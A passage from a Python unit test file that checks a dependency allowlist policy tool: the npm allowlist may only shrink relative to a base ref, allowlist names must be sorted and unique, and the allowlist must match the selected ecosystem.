            )
            allowlist.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "npm",
                        "allowed_dependency_names": ["typescript", "vitest"],
                    }
                ),
                encoding="utf-8",
            )

            errors = io.StringIO()
            with contextlib.redirect_stderr(errors):
                result = policy.main(
                    [
                        "check",
                        "--ecosystem",
                        "npm",
                        "--root",
                        str(root),
                        "--allowlist",
                        str(allowlist),
                        "--base-ref",
                        "HEAD",
                    ]
                )

            self.assertEqual(result, 1)
            self.assertIn("approved dependency set may only shrink", errors.getvalue())
            self.assertIn("vitest", errors.getvalue())

    def test_allowlist_requires_sorted_unique_names(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "allowlist.json"
            path.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "cargo",
                        "allowed_dependency_names": ["toml", "serde", "serde"],
                    }
                ),
                encoding="utf-8",
            )

            with self.assertRaisesRegex(policy.PolicyError, "sorted and unique"):
                policy.load_allowlist(path)

    def test_allowlist_requires_the_selected_ecosystem(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "allowlist.json"
            path.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "cargo",
                        "allowed_dependency_names": ["serde"],
                    }
                ),
                encoding="utf-8",
            )

            with self.assertRaisesRegex(policy.PolicyError, "npm allowlist"):
                policy.load_allowlist(path, "npm")


if __name__ == "__main__":
    unittest.main()
